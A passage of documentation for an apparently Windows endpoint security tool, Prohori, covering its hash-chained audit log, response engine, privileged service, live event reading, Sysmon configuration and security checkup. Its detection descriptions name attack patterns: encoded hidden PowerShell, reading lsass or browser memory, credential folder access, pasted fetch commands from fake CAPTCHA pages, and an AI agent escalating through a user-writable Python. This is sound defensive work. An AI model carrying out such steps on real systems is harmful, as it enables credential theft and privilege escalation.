  named, or `proposed`, `refused`, `failed`, `skipped`) and, if you like, a part of the `target`.

## The audit log

Every alert, decision and action is recorded in an append-only log that shows any change
afterwards. The low-latency path writes alerts and decisions to it (`EndpointPath(audit=...)`),
and the [response engine](#the-response-engine) writes every action and undo.

```powershell
prohori audit verify --dir C:\ProgramData\Prohori\audit --copy E:\prohori-checkpoints
prohori audit show --dir C:\ProgramData\Prohori\audit --kind decision --last 20
```

**How it works.**

- Each record is one line of ASCII-only JSON (`seq`, `time`, `kind`, `data`, `prev`), where
  `prev` is the SHA-256 of the exact bytes of the line before. Changing, removing or reordering
  a line breaks the chain at that point.
- `audit.head.json` holds the last record's number and hash, signed, and is replaced after
  every record, so removing records from the end shows too.
- Every 100 records or 5 minutes, a signed checkpoint record is written and the head is copied
  to a second folder, if one is set (a USB drive or a synced folder). If the log and its head
  are both cut back, the copy still remembers how far the log went.
- Files rotate at 16 MiB; each new file chains to the last line of the one before.
- Every write is flushed to disk before the next. An unfinished last line (a crash in the
  middle of a write) is a warning, not tampering: the writer removes it on its next start and
  records how many bytes it removed, with their hash.
- On Windows, a file that another program holds open cannot be replaced or renamed. That is tried
  again for up to half a second, and then left for a few seconds (the head) or a minute (the
  rotation), while records go on being written. A signed checkpoint covers what the head does not,
  `verify` says so as a warning, and `prohori service status -f json` shows it as `audit_problem`.
- Only one program writes the log at a time; a second is refused. The service keeps its lock in a
  folder only administrators can open, since whoever may read a file may lock it.

**What `verify` reports.** With the key, a log whose head is not signed, or signed with another
key, does not check out. Without the key only the chain is checked, and it says so. The first place the log stops checking out, with the file, the line
and the last record that still checks out. A changed record shows at the record after it,
because that record carries the hash of the original ("seq 8 does not follow seq 7: one of them
was changed"); a removed or moved record shows where the numbering jumps; records cut from the
end show against the head; a head rolled back to an older one shows against the copy.

**The key and its limits.** Checkpoints and the head are signed with HMAC-SHA256, using a
random key. The installed service keeps its key in a file only SYSTEM and Administrators can
read (see [How it is installed](#how-it-is-installed)), so no program running as you can forge
its checkpoints. A log kept by hand (`--dir`) uses a key in the operating system's credential
store (Windows Credential Manager, through the `endpoint` extra), which any program running as
you, an AI agent included, could read: there the signature stops other users and anyone editing
a copied log offline, not a program running as you. Someone with
administrator rights can delete the whole log, its head and the key: the copy in a second folder
and the service's heartbeat are what make that visible, not prevent it. Records written after
the last copy can be removed along with the head without the copy noticing.

### A second folder for the log's state

```yaml
audit:
  copy_to: 'E:\Prohori-copy'     # on another disk, a stick or a synced folder; it must exist
```

Who becomes administrator can delete the log and the copy of its state on the same disk. With `copy_to`, the service also writes the signed state to a folder
of yours, about every hour and whenever the policy is read. The daily check compares the log with it while the folder is there, and
`prohori audit verify --copy E:\Prohori-copy` does so by hand, also on another PC. It holds one small file without names or events. `prohori service status` says
whether the last copy was written; a stick that is not plugged in is no error. The service follows no links on the way to it.

## The response engine

The response engine carries out decisions and records how to undo each action. It works on
Windows through `WindowsOS` (psutil, the NetSecurity PowerShell module, `icacls` and the
registry, in the `endpoint` extra), tested on GitHub's Windows machines, and on Linux and, in part, on a Mac. The
[service](#the-service) feeds it its alerts; what it may do is up to your policy.

```powershell
prohori respond list --dir C:\ProgramData\Prohori\audit
prohori respond list --dir C:\ProgramData\Prohori\audit --all -f json
prohori respond undo act-42
prohori respond release --all
prohori respond recovery-script -o prohori-recover.ps1
```

`undo` and `release` need an administrator prompt. When the service runs they go through it
([The service](#the-service)); otherwise they need `--dir` and the audit key in the credential
store, never create a key, and refuse to act when the audit log does not verify.

**Measured on a real Windows machine** (the `Endpoint live` workflow, on every change to the
endpoint code): suspending a process through the engine, with the audit log syncing every record
to disk, must stay under 0.5 s at the 95th percentile; the helper's heartbeat must stop while
suspended and continue after resume; firewall blocks must appear in Windows' active store and be
gone after `release --all` and after the recovery script; a quarantined file must come back
byte-identical; a `Run` value must be removed and restored. The job fails if any rule is left in
the `Prohori` group.

**Only `enforce` acts.** An `ask` decision becomes a question that acts only when you approve it;
`observe` does nothing.

### Answering a question

```bash
prohori respond waiting          # what Prohori wants to do, and why
prohori respond approve prop-57  # do it; `respond undo` takes it back
prohori respond decline prop-57  # leave it
```

- **Only an administrator answers,** through the administrator prompt or `sudo`. Otherwise the program that is being asked about
  could answer for you. Reading the questions needs no such rights.
- **It is checked again when you approve.** If the program has ended or its number belongs to another one, nothing is done and you are told so.
- **The same question is asked once,** and nobody has to answer: after 12 hours it is closed and nothing is done. At most 100 wait; then
  the oldest goes. A restart of the service drops them all.
- **For a downloaded or untrusted program** the answer is remembered: declined means it may run from now on.
- **The program runs on while the question waits.** Use `enforce` where that is too late.
- Every question and answer is in the audit log (`prohori audit show --kind proposal`).
- **You are told:** a [window on your screen](#messages-on-your-screen) shows the question with both commands. It has no button that answers.

### Messages on your screen

The service opens a window on your screen (on Linux a notification of your desktop) when it did something, wants to do something and asks,
or raised a critical alert and did nothing. It says what happened, why, and what to type:

```text
Prohori froze a program: update.exe
Why: PowerShell runs hidden with an encoded command
If you know it and want it back, type in a terminal:
    prohori respond undo act-118

This window only informs you. Prohori never asks for a password.
```

```yaml
messages:
  screen: true        # false: no windows
  alerts: critical    # lowest severity told when nothing was done: low, medium, high, critical, none
  per_hour: 6         # at most so many windows an hour (1 to 60)
  send: true          # also through notify.env, if there is one
  weekly: true        # five lines about the last seven days, once a week
```

- **One window at a time.** What happens meanwhile waits and is summed up in the next one. The same alert about the same program is told
  once an hour.
- **While you are away nothing is lost:** it waits until you sign in, for up to 24 hours. A window nobody closes is replaced after 5 minutes by one
  with what is new.
- **Only you see it:** the user who installed the service, and nobody else who is signed in to the PC.
- **It never asks for anything.** One button closes it. If a window says it is Prohori and wants a password or a click on "yes", it is not Prohori.
- `prohori service test-message` shows one, and `prohori service status` says how many were shown and how many wait.
- **Elsewhere too:** an administrator can have the same messages sent to a [webhook, Slack or by mail](NOTIFY.md#from-the-service-on-your-pc).

### Your week in five lines

```bash
prohori summary              # the last 7 days
prohori summary --days 1     # today
```

```text
2026-12-19 to 2026-12-25
  Watched on 6 of 7 days.
  4 alerts: 1 critical, 3 high. Most often: PowerShell runs hidden with an encoded command (3).
  Prohori acted: 1 program frozen. Still in effect: 1 (prohori respond list).
  No question waits for you.
  3 settings need attention (prohori checkup).
```

Once a week the service tells the same as a message, also through `notify.env`. A PC that stays silent there for more than a week is off, or Prohori no longer
runs on it. `messages: {weekly: false}` turns the weekly message off. The numbers come from the audit log, the days are days of UTC, and at most 31 days
are kept in mind; `--dir` counts any audit folder, without the service.

### How an action is checked

**Every action is checked again just before it runs**, against the machine as it is then:

- **The process.** Alerts carry a pid but no start time, and Windows reuses pids. The process
  now holding the pid is acted on only if it started no later than the alert's first event and
  its executable (or, if the alert has none, its name) matches the alert. A pid alone is not
  enough.
- **The never-touch list** is checked on the live process, not only on the alert, along with
  Prohori's own processes.
- **Files** in a protected folder (`%SystemRoot%`, `%ProgramFiles%`, `%ProgramData%\Prohori`,
  the key folders such as `.ssh` and `.aws`, `.git` and the policy's `protected_paths`) are never
  moved.
- **Addresses** that are loopback, unspecified or multicast are never blocked.

A refused action changes nothing and is recorded with the reason.

**The undo journal.** Each action is written to the audit log *before* it runs, with what is
touched, how to undo it and when it ends; then `done` or `failed` is written. If Prohori stops
between the two, the action is undone at the next start: every undo is safe to repeat (resuming a
running process or removing a missing rule changes nothing). A failed action is undone at once.
The journal is only trusted when the audit log checks out; if `verify` finds a problem, Prohori
does not act on the actions it lists, and `respond list` says so.

**How long actions last.**

- Network blocks, isolation and lowered priority end when the playbook's `ttl` passes (15 minutes
  by default). The service checks at start-up and on a timer.
- A suspended process, a quarantined file and a disabled start-up entry stay until you undo them.
  Ending these by timer would hand the threat back.

**Undo never overwrites.** A file is restored only if its original path is still free and its
content is unchanged in the quarantine; a registry value only if nothing else was written there
since. Otherwise the undo is refused and recorded, and the action stays in effect. Files are not moved through links either: when a folder
on the way was replaced by a link or junction, the file stays where it is, since it would land somewhere else.

**Quarantine** is a folder per action under `C:\ProgramData\Prohori\quarantine\<id>\`: the file
with `.quarantine` added to its name and running it denied, and `record.json` with its original
path and SHA-256, so it can be restored by hand.

**Prohori limits itself (R5).** More than 10 enforced actions in one minute trip a breaker: from
then on Prohori proposes instead of acting, raises a `PRH-SELF-001` alert, and stays that way,
across restarts, until you reset it with `prohori respond reset-limit` (administrator rights needed). Actions you approve do not count.

## The service

The service is the part of Prohori that runs all the time in the background, with the rights it
needs, while everything you (or an AI agent) run stays unprivileged. It is built as a Windows
service with its own copy of Python, and a GitHub test machine installs, queries, stops and
removes it with `prohori service` on every change. It reads Windows' own event logs as they
are written ([Live Windows events](#live-windows-events)); `prohori service sysmon` sets up
Sysmon, which shows much more ([Sysmon](#sysmon)). See
[Installing it on your PC](#installing-it-on-your-pc) for when and how to install it.

```powershell
prohori service status
prohori service status -f json
```

**What it does.** It owns the response engine, the low-latency path and the audit log. At start
it writes a heartbeat record, undoes actions whose outcome was never recorded and ends timed
actions whose time is up; then it writes a heartbeat every minute and checks expiry every 30
seconds.

**"Prohori was stopped without notice."** If the last heartbeat before a start is more than three
minutes old and was not followed by a stop or a sleep record, something stopped Prohori without
warning (it was killed, or the PC lost power). That gap is recorded and shown by `prohori service
status`. Shutting down, restarting or sleeping writes its own record first, so it is never reported
as a gap.

**How programs talk to it.** Through a named pipe, `\\.\pipe\prohori-service-v1`, with a small
versioned protocol (JSON messages with a length in front; requests up to 64 KiB, answers up to
1 MiB). Only SYSTEM, Administrators and the user who installed Prohori may connect; network
logons are refused, and so are clients on other machines.

- **Weakening protection needs an administrator prompt.** Undoing actions, releasing everything,
  resetting the self-limit, reloading the policy and stopping the service are refused unless the
  caller's token is elevated (Prohori reads the elevation from the caller's own token, not from
  group membership, which a normal admin session also shows). Reading the status and the list of
  actions is open to the allowed users.
- **No request names a file.** The service only uses its own folders, so a program cannot make it
  open a path of its choosing.
- **The policy file stays the only source of truth.** To change the mode or an allow entry, edit
  the policy file (only administrators can) and reload it. A file with a mistake is refused and
  the policy in force stays; `status` shows the problem.
- **The client checks the server.** Any program could create a pipe with Prohori's name before
  the service starts, to show a fake "protected" status or swallow your commands. The command
  line asks Windows which process serves the pipe and which process runs the `Prohori` service
  from which file, and refuses (with a warning) unless they are the same process and the file is
  the installed one under `C:\Program Files\Prohori`. Only an administrator can install
  or change a service, and this check also works from an ordinary prompt.
- **While the service runs, `prohori respond undo` and `release --all` go through it**, because it
  holds the audit log. Without the service they act directly, as before.

### How it is installed

**Its own Python.** The service is frozen with PyInstaller into one folder,
`prohori-service.exe` and its libraries, built by GitHub Actions (`scripts/build_service.py`).
Builds of `main` carry a signed provenance record (`gh attestation verify`); releases attach the
build as `prohori-service-windows-x64.zip`. It never runs a Python installed for your user or a
development `.venv`, and it ignores `PYTHONPATH`, `PYTHONHOME` and `sitecustomize.py`.

**Folders.**

| Folder | What is in it | Who may change it | Who may read it |
| ------ | ------------- | ----------------- | --------------- |
| `C:\Program Files\Prohori\<install id>` | the frozen service | SYSTEM, Administrators | everyone (read and run) |
| `C:\ProgramData\Prohori` | `policy.yml`, `audit`, `checkpoints` | SYSTEM, Administrators | users |
| `…\keys`, `…\quarantine`, `…\snapshots` | the audit key, quarantined files, registry snapshots | SYSTEM, Administrators | SYSTEM, Administrators |

- **Taken over at every start.** Any user may create folders in `C:\ProgramData`, so the service does
  not trust what it finds there. At each start it makes Administrators the owner of its folders,
  sets their access lists (nothing inherited), removes junctions and links instead of following
  them, and deletes anything inside that an ordinary user made (a planted policy or audit key is
  never used).
- **The audit key.** The installed service signs its audit log with a key in
  `C:\ProgramData\Prohori\keys\audit.key`, created inside the locked folder, so no program
  running as you can read it or forge a checkpoint. `prohori audit verify --dir
  C:\ProgramData\Prohori\audit` checks the signatures from an administrator prompt, and the chain alone
  from an ordinary one.
- **The service itself** runs as LocalSystem, starts with Windows and is restarted by Windows if
  it fails. Signed-in users may query it; only administrators may stop or change it. It stores
  the SID of the user who installed it in its own registry key, which only administrators can
  change, and admits that user to the pipe.
- **Every way out is recorded.** A stop, a shutdown or restart (including Windows' early
  "preshutdown" notice), a `stop` over the pipe or an error each write one `stop` record; sleep and
  wake write their own. So only a kill or a power cut leaves a gap.

### Installing it on your PC

It is a few minutes, and everything can be undone. Without Sysmon (step 5), Prohori sees only
what Windows itself logs, which on a home PC is little ([Live Windows events](#live-windows-events)).

1. **Create a System Restore point.** Start menu, type *Create a restore point*, open it,
   choose **Create...**, name it `before Prohori`, and wait for *created successfully*.
2. **Get the build.** Download `prohori-service-windows-x64.zip` from the newest
   [release](https://github.com/UtshaBasak/Prohori/releases) (from v1.3.0), and install the
   same version of the command line (`pipx install "prohori[endpoint]==2.0.0"`). Unzip it, for example to
   `Downloads\prohori-service`. A build of unreleased changes is the
   **prohori-service-windows-x64** artifact of the newest successful *Endpoint live (Windows)*
   run of `main`, under the repository's **Actions** tab (kept for 90 days).
3. **Check where it came from** (optional, needs the GitHub CLI):
   `gh attestation verify prohori-service-windows-x64.zip --repo UtshaBasak/Prohori`.
4. **Install** from an ordinary PowerShell window:

   ```powershell
   prohori service install --from "$env:USERPROFILE\Downloads\prohori-service\prohori-service"
   ```

   Read what it will do, answer `y`, and approve the administrator prompt: it names
   `prohori-service.exe`. Then `prohori service status` shows it running in `observe` mode.
5. **Set up Sysmon** (recommended): `prohori service sysmon` says what your PC has, and
   `prohori service sysmon --install` sets it up behind the same prompt
   ([Sysmon](#sysmon)). If Windows asks for a restart, restart and run it again.

**Why the prompt runs Prohori's executable and not Python.** Any program running as you, an AI
agent included, can change the files of a Python installed for you. If the administrator prompt
ran that Python, such a program would get administrator rights the moment you approved. So
`start`, `stop` and `uninstall` run the installed `prohori-service.exe`, which only
administrators can change. `install` has to run the executable of the build you downloaded,
which is why you check where it came from first; `update` does the same with the newer build. Approve a prompt only when you started the
command yourself.

**Updating.** Update the command line, then run `prohori service update --from FOLDER` with the unpacked new build; the desktop app has the button **Update protection** for it. The new build is copied
beside the old one, the service is stopped for a moment, and the old build is deleted only when the new one answers; otherwise the old one is put back. A paused service stays paused, so there the new build is not tried. If the power fails in that minute, Windows starts the new build; the old one still lies beside it, and running the update again puts things in order. The policy, the audit log, the quarantine and
everything in effect are kept. Run `prohori service sysmon --install` again if the changelog names a new configuration.

**Stopping and removing.**

- `prohori service stop` stops watching until `prohori service start` (both ask for the prompt);
  actions in effect stay.
- `prohori service uninstall` first undoes temporary containment (frozen programs with all that belongs to
  them, network blocks, isolation) and removes nothing if that fails, so Prohori is never removed while your
  PC is still cut off. Quarantined files and disabled startup entries stay as they are; the data
  folder with the audit log, the quarantine and the snapshots is kept, so you can still check
  the log or restore files with the recovery script.
- `prohori service uninstall --remove-data` deletes the data folder too, and is refused while a
  quarantined file or a disabled entry is still recorded: restore or undo it first
  (`prohori respond undo ID`).
- What the commands keep for **you** stays in your home folder, `.prohori`: the guard's copies and session logs, approved agent files, known extensions. Delete that folder yourself when you no longer
  need it, after you have taken the guard's hook out of your agents' settings (`prohori guard hook-config` shows what it looks like).
- Each install goes to its own folder, `C:\Program Files\Prohori\<install id>`. The files the
  uninstaller itself still uses are left in that folder, marked for deletion at the next
  restart, and the next install deletes them too; installing again right away is fine, because
  the new install uses a new folder.

## Live Windows events

The service reads Windows event logs as they are written (`EvtSubscribe`), maps each event with
the same code that reads exported logs ([PARSERS.md](PARSERS.md#windows_security)), and runs it
through the rules and the policy at once.

| Channel | What Prohori reads | Notes |
| ------- | ------------------ | ----- |
| `Microsoft-Windows-Sysmon/Operational` | everything Sysmon writes: process starts with hashes, network connections, DNS lookups, file and registry changes | only when Sysmon is installed; picked up within a minute of installing it, without a restart |
| `Security` | sign-ins and account changes, 4688 process starts, 4663 object access, 1102 log cleared | 4688 needs *Audit Process Creation* on, and its command line a second setting; 4663 needs file system auditing and audit entries on the files |
| `Microsoft-Windows-PowerShell/Operational` | 4104 script blocks | without script block logging, only blocks Windows itself finds suspicious. The same for PowerShell 7, next line |
| `PowerShellCore/Operational` | 4104 script blocks of PowerShell 7 (from 1.10) | exists only where PowerShell 7 was installed with its event log; not mentioned when it is missing |
| `Microsoft-Windows-TaskScheduler/Operational` | 106, 140, 141: scheduled tasks created, changed, deleted | this log is off by default on many PCs |
| `Microsoft-Windows-Windows Defender/Operational` | 1116, 1117 detections; 5001, 5007, 5010, 5012 protection switched off or changed | missing when another antivirus replaces Defender |
| `System` | 7045 new services, 104 log cleared, start-up, shutdown, sleep and wake | |

Each channel's query selects only these events, so Windows filters the rest.

Some of what they say is an alert by itself (from 1.10, ADR-0162):

| Rule | What happened | Where it comes from |
| ---- | ------------- | ------------------- |
| PRH-WIN-024 (high) | Microsoft Defender found malware; the alert joins the [story](#one-story) of the program that wrote or started the file | Defender's log |
| PRH-WIN-026 (medium) | A local account was made | the Security log, event 4720 |
| PRH-WIN-027 (medium) | A program for remote access, such as AnyDesk or TeamViewer, starts on this PC for the first time. Those that ran when Prohori began are known and not told. A renamed one is known by the names its maker wrote into it | process starts |
| PRH-WIN-028 (high) | A command that hides or fetches something was put into the Run window (Windows+R) or the address bar of the Explorer. False "I am not a robot" pages ask for that | Windows' own list of what was typed there, looked at every two seconds |

- **What you type there stays yours.** Prohori remembers the list in memory only. Nothing but a suspicious command goes into an alert and the audit log.
- **Not seen:** a command pasted into a terminal that was open already (the rules for scripts and process starts still see what it does), a remote-access program under
  another name, and one that runs in the browser.

- **What is missing is said plainly.** `prohori service status` lists each channel (`reading`,
  `missing`, `disabled`, `denied`) and, under *What Prohori cannot see*, every gap: no Sysmon,
  a log that is off, process creation auditing or command lines off, script block logging off,
  file system auditing off. These checks only read settings; `prohori checkup` lists them too,
  and `prohori checkup fix` turns them on.
- **Prohori does not alert on itself.** The response backend runs PowerShell (with
  `-EncodedCommand`, which a rule looks for), `icacls` and `netsh`. Events from the service's
  own process, from the processes it starts and from theirs are dropped and counted (`own`); a
  started process is remembered for ten minutes, so a reused process id is not hidden for long.
- **Nothing is skipped across restarts.** Each channel keeps a bookmark: the newest record that
  was evaluated, with every older one evaluated too. It is saved every five seconds and at stop,
  in `C:\ProgramData\Prohori\state`, which only SYSTEM and administrators can change (anyone
  who could write it could make Prohori skip events). The next start reads from there. If that
  record is gone (the log was full, or it was cleared), reading starts at the oldest record left
  and the channel's status says so. The very first start reads only new events.
- **Channels race each other**, so events wait 300 ms (by their own time) and are released
  oldest first; an event that still arrives after a newer one is counted as late for its
  channel. Sysmon often is (it writes up to a second after an event's time): its late events
  still get their single-event alerts, but threshold and sequence rules skip them (ADR-0073);
  the status counts them (`late` per channel, `events_late` for the rules). A storm of events cannot exhaust memory: at most 50,000 wait to be read, and any
  beyond that are dropped, counted and shown as a gap.
- **One bad event never stops the service.** A batch that fails is recorded in the audit log and
  reading goes on; an unreadable event is counted per channel.

The live test turns on process creation auditing on a GitHub Windows runner, starts PowerShell
with an encoded command 20 times and measures the time from each event to its alert in the
installed service's audit log (p95 under one second); a second test does the same with
Sysmon's events ([Sysmon](#sysmon)). Each channel's status reports how long after their time
events arrive and are fed to the rules (`arrival_ms`, `release_ms`).

| Source (GitHub Windows runner) | Event to alert, p50 / p95 | Arrival after the event's time, p50 / p95 | Prohori's own share |
| ------------------------------ | ------------------------- | ----------------------------------------- | ------------------- |
| Security 4688 | 0.35 s / 0.67 s | 0.33 s / 0.55 s | about 5 ms |
| Sysmon event 1 (built-in Sysmon) | 0.74 s / 1.06 s | 0.62 s / 1.10 s | about 5 ms |

Sysmon writes its events up to about a second after their time (PowerShell's channel, in the
same run, arrived in 18 ms), so with Sysmon the one-second target is missed at the 95th
percentile by Sysmon's own delivery, not by Prohori. Figures from one run each; they vary a
little between runs (Sysmon p95 1.04 to 1.07 s over three runs).

**Without Sysmon and without process creation auditing**, Windows logs no process starts at
all. Then the service lists the running processes once a second and reports each new one as a
process start (log source `process-poll`), so the process rules still work; the status says
that programs running for less than a second are missed. It stops as soon as Sysmon is read or
auditing is known to be on. While Sysmon is read, Security 4688 process starts are skipped
(counted as `skipped`), so one start is never counted twice.

### Sysmon

[Sysmon](https://learn.microsoft.com/windows/security/operating-system-security/sysmon/overview)
(Microsoft) logs process starts with hashes, network connections, DNS lookups and file and
registry changes. Prohori never ships it: Microsoft's Sysinternals terms allow no
redistribution ([LICENSES.md](LICENSES.md#sysmon)).

```powershell
prohori service sysmon              # what this PC has
prohori service sysmon --install    # set it up for Prohori (administrator prompt)
```

| Your PC | What `--install` does |
| ------- | --------------------- |
| Windows 11 24H2 or 25H2 with the March 2026 update, or Windows Server 2025 (built-in Sysmon, off) | turns the optional feature `Sysmon` on (DISM), then installs Sysmon with Prohori's configuration; if Windows needs a restart first, it says so and you run it again after restarting |
| Sysmon already installed (built-in, or from Sysinternals) | saves its current configuration to `C:\ProgramData\Prohori\state\sysmon-before-prohori.reg` (restore with `reg import` from an administrator prompt), then replaces it with Prohori's |
| neither | nothing: install the latest Windows updates, or Sysmon from Sysinternals, and run it again |

- **Only Windows' own programs and the installed Sysmon run elevated.** The step runs in the
  installed `prohori-service.exe`, calls `dism.exe` and runs the Sysmon program the service
  manager names, accepted only inside the Windows folder. Prohori does not use `winget` to get
  Sysmon: winget puts it in a folder you (and so any program running as you) can change, and
  that program would then run as administrator.
- **Installing accepts Microsoft's licence terms for Sysmon** for you; the command says so and
  asks first.
- **Prohori's configuration** comes from the install folder (only administrators can change
  it). It logs every process start, network connection and DNS lookup; unsigned libraries;
  remote threads; access to `lsass.exe` and, from 1.10, to browsers; programs, scripts and startup items written; changes to
  autostart, service, Winlogon, Defender and LSA registry keys; files written in key and
  credential folders (`.ssh`, `.aws`, `.azure`, `.config\gcloud`, `.kube`, `.gnupg`,
  `.docker`); programs and scripts deleted anywhere; and, since step 52d, any file deleted in a
  folder under `C:\Users`, except in `AppData` and in folders tools rebuild (`node_modules`,
  `.git\objects`, virtual environments, caches), for the AI agents' process trees. It turns off
  clipboard capture, copies of deleted files (which can fill a disk) and Sysmon's blocking
  features: Prohori only watches. A Sysmon set up before step 52d keeps the old configuration
  until `prohori service sysmon --install` is run again.
- **From 1.10** the configuration also names who may read a browser's memory (PRH-SPY-006). Run `prohori service sysmon --install` once more to get it.
- **The service picks Sysmon up within a minute**, without a restart.

What the settings cost:

<!-- sysmon-load:start -->
Generated from `results/sysmon_load.json`, written by a live test on GitHub's Windows (2026-12-25, commit `78870c1`). The same work each time: 60 short programs, 300 files written and deleted, a browser started three times, and every process listed three times. Do not edit by hand.

| Settings | Events | of those: libraries (7) | opened processes (10) | Processor time of Sysmon | of Prohori | The work took |
| --- | ---: | ---: | ---: | ---: | ---: | ---: |
| Settings before 1.10 | 576 | 0 | 14 | 2.2 s | 0.8 s | 15.7 s |
| Settings of today | 786 | 0 | 253 | 0.9 s | 1.3 s | 13.5 s |
| With every library logged (not done) | 2,658 | 1,892 | 255 | 1.2 s | 2.4 s | 14.1 s |

Of 30 renamed files Sysmon wrote 0 events, even with every file event switched on.
<!-- sysmon-load:end -->

The first run also starts the browser for the first time, so its longer time says nothing about the settings.

- **Removing Sysmon** is yours to decide: `prohori service uninstall` leaves it. To remove it,
  run `sysmon -u` from an administrator prompt (built-in: then turn the feature off in *Windows
  features*).

The built-in and the Sysinternals Sysmon write the same channel
(`Microsoft-Windows-Sysmon/Operational`), provider and event schema, and cannot be installed
together; the live test checks the one its runner has and prints what it found.

## Security checkup

`prohori checkup` shows which Windows protections are on, what each one is for, and what to do
about those that are not (ADR-0071). It only reads: nothing on the PC is changed. For most
findings Prohori can make the change for you, with an undo (`prohori checkup fix`, below). The
service runs the checkup every day and alerts when a protection is switched off
([In the service](#in-the-service)).

```bash
prohori checkup                 # every check, then what needs attention, most important first
prohori checkup --details       # also say why each check matters
prohori checkup -c smb1 -c uac  # only these checks
prohori checkup --list          # the check IDs
prohori checkup -f json         # for scripts
```

Each check gives one status:

| Status | Meaning |
| ------ | ------- |
| OK | The protection is on and set well. |
| Weak | On but weaker than it should be (audit only, part of it off, out of date), or off where turning it on can get in the way of something. |
| At risk | A protection that is on by default was turned off, or a setting is dangerous in itself. |
| Needs admin | It could not be read from an ordinary prompt; run the command from an administrator prompt. |
| Unknown | It could not be read, or Windows' answer was not understood. Nothing is guessed. |
| N/A | It does not exist on this edition, or another antivirus is in charge. |

| Check | ID | Area | Risk when not right | Prohori can fix it |
| ----- | -- | ---- | ------------------- | ------------------ |
| Antivirus real-time protection | `defender-realtime` | Antivirus | high | yes |
| Cloud-delivered protection | `defender-cloud` | Antivirus | medium | yes |
| Tamper protection | `defender-tamper` | Antivirus | high | no (advice only) |
| Potentially unwanted app blocking | `defender-pua` | Antivirus | medium | yes |
| Antivirus definitions | `defender-signatures` | Antivirus | high | no (advice only) |
| Controlled folder access (ransomware protection) | `controlled-folder-access` | Antivirus | medium | yes |
| Network protection | `network-protection` | Antivirus | medium | yes |
| Attack surface reduction rules | `asr-rules` | Antivirus | low | yes |
| SmartScreen for apps and files | `smartscreen` | Apps and browsing | medium | yes |
| Smart App Control | `smart-app-control` | Apps and browsing | low | no (advice only) |
| Windows Firewall | `firewall` | Firewall and network | high | yes |
| Firewall logging | `firewall-logging` | Firewall and network | low | yes |
| Encrypted DNS | `encrypted-dns` | Firewall and network | low | yes, from 1.10 (Windows 11) |
| Memory integrity (core isolation) | `memory-integrity` | Device security | medium | yes, after a restart |
| Local Security Authority protection | `lsa-protection` | Device security | medium | yes, after a restart |
| Vulnerable driver blocklist | `driver-blocklist` | Device security | medium | yes, after a restart |
| Secure Boot | `secure-boot` | Device security | medium | no (advice only) |
| TPM security chip | `tpm` | Device security | low | no (advice only) |
| Kernel DMA protection | `kernel-dma` | Device security | low | no (advice only) |
| Drive encryption | `device-encryption` | Device security | medium | no (advice only) |
| Sign-in after sleep | `sign-in-after-sleep` | Device security | medium | no (advice only) |
| A copy of your files elsewhere | `backup` | Device security | medium | no (advice only) |
| Limits for containers (WSL, Docker Desktop) | `container-limits` | Device security | low | no (advice only) |
| Windows Update | `windows-update` | Updates and accounts | high | no (advice only) |
| User Account Control | `uac` | Updates and accounts | high | yes, after a restart |
| Everyday account | `local-admin` | Updates and accounts | low | no (advice only) |
| SMBv1 file sharing | `smb1` | Remote access | high | yes, after a restart |
| Remote Desktop | `remote-desktop` | Remote access | medium | yes |
| Remote Registry service | `remote-registry` | Remote access | low | yes, after a restart |
| PowerShell 2.0 | `powershell-2` | Logging | medium | yes |
| PowerShell script block logging | `script-block-logging` | Logging | low | yes |
| Process start logging with command lines | `command-line-auditing` | Logging | low | yes |
| AutoRun | `autorun` | Logging | low | yes |
| Security log size | `security-log-size` | Logging | low | yes |

### Fixes

```bash
prohori checkup fix --list                    # the fixes, and those in effect
prohori checkup fix script-block-logging      # say what changes, ask, then do it
prohori checkup fix --undo script-block-logging
```

A fix is made by the running service, behind the Windows administrator prompt, never by your
own Python (ADR-0072). It says what it changes, warns when it can get in the way of something
(Controlled folder access, network protection, the firewall, SMBv1, Remote Desktop) and asks
first. Then the service:

1. reads every setting the fix changes and keeps only those not already right;
2. records each one's previous value in the audit log before anything changes;
3. writes them, reads them back and runs the check again; if Windows did not take the change
   (Tamper Protection, a Group Policy, another antivirus in charge), it puts back what it wrote
   and says so;
4. records the outcome. Fixes that need a restart say so instead of checking again.

`--undo` writes the recorded previous values back: a value that did not exist is deleted again,
never set to 0. Only fixes that an undo truly reverses are offered: LSA protection is turned on
without its firmware lock; SMBv1 and PowerShell 2.0 are disabled, never removed; attack surface
reduction rules are added and removed one by one, so your other rules stay. Tamper Protection,
Smart App Control, Secure Boot, the TPM, Kernel DMA protection, drive encryption
and Windows Update stay advice only. A fix is refused where it does not apply (attack surface
reduction rules and Remote Desktop on Home, LSA protection before Windows 11 22H2) or a Group
Policy controls the setting, and turning Remote Desktop off from a Remote Desktop session needs
`--allow-remote-session`. Fixes are not containment: releasing containment, the recovery script
and uninstalling Prohori leave them as they are, and `uninstall --remove-data` is refused while
any is in effect, because the audit log holds what they replaced.

Where each reading comes from, and which editions have it, is in ADR-0071. Smart App Control is
suggested only where Windows can turn it back on without a reset (24H2 and 25H2 from the April
2026 update, and 26H2); elsewhere an "off" Smart App Control is shown as N/A, with the reason.
Unit tests never read the PC running them; the live job reads a GitHub Windows runner.

### In the service

`prohori service look-now` has the service take its regular looks at once: the checkup, your agents' files, browser extensions, what starts by itself, drivers, devices
and the network.

The service runs the checkup a few minutes after it starts and again whenever a day has passed
since its last run, on a thread of its own so events go on being evaluated (ADR-0074). It reads
as SYSTEM, so every check has an answer, and reads your own settings (AutoRun, for example) from
the account that installed it. Each run is recorded in the audit log (a `checkup` record with
every check's status) and compared with the run before, a run from before a restart too, so a
protection switched off while Prohori was stopped shows at the next start.

| Rule | Alerts when |
| ---- | ----------- |
| PRH-WIN-008 (high) | A high-risk protection got weaker: real-time or tamper protection, the firewall, UAC, SMBv1 |
| PRH-WIN-009 (medium) | A medium or low-risk one did: cloud protection, SmartScreen, memory integrity, Remote Desktop, logging |
| PRH-WIN-007 (high) | Defender reports real-time protection turned off (event 5001), at once, from the live Defender log |
| PRH-WIN-010 (high) | The audit log no longer verifies (below) |

Only a drop alerts: OK to weak or at risk, weak to at risk. The first run is a baseline (what is
off then is shown by `prohori checkup`, not alerted); a check that cannot be read in one run
keeps its last status, so OK, then unknown, then weak still alerts. Left out, and recorded with
the reason: signatures and Windows Update going out of date (nobody switched them off), changes
made with `prohori checkup fix` or its undo, and real-time protection when Defender's own event
5001 already raised PRH-WIN-007. Defender's event 5007 (any setting changed) gets no rule of its
own: it fires for every preference change; the daily run catches the settings that matter.
With the default policy these alerts are only recorded; no policy action fits them.

**The audit log checks itself** (threat S2.7) in the same run, with the key and checkpoint copy
the service signs with: a changed, removed or reordered record, or a log rolled back, raises
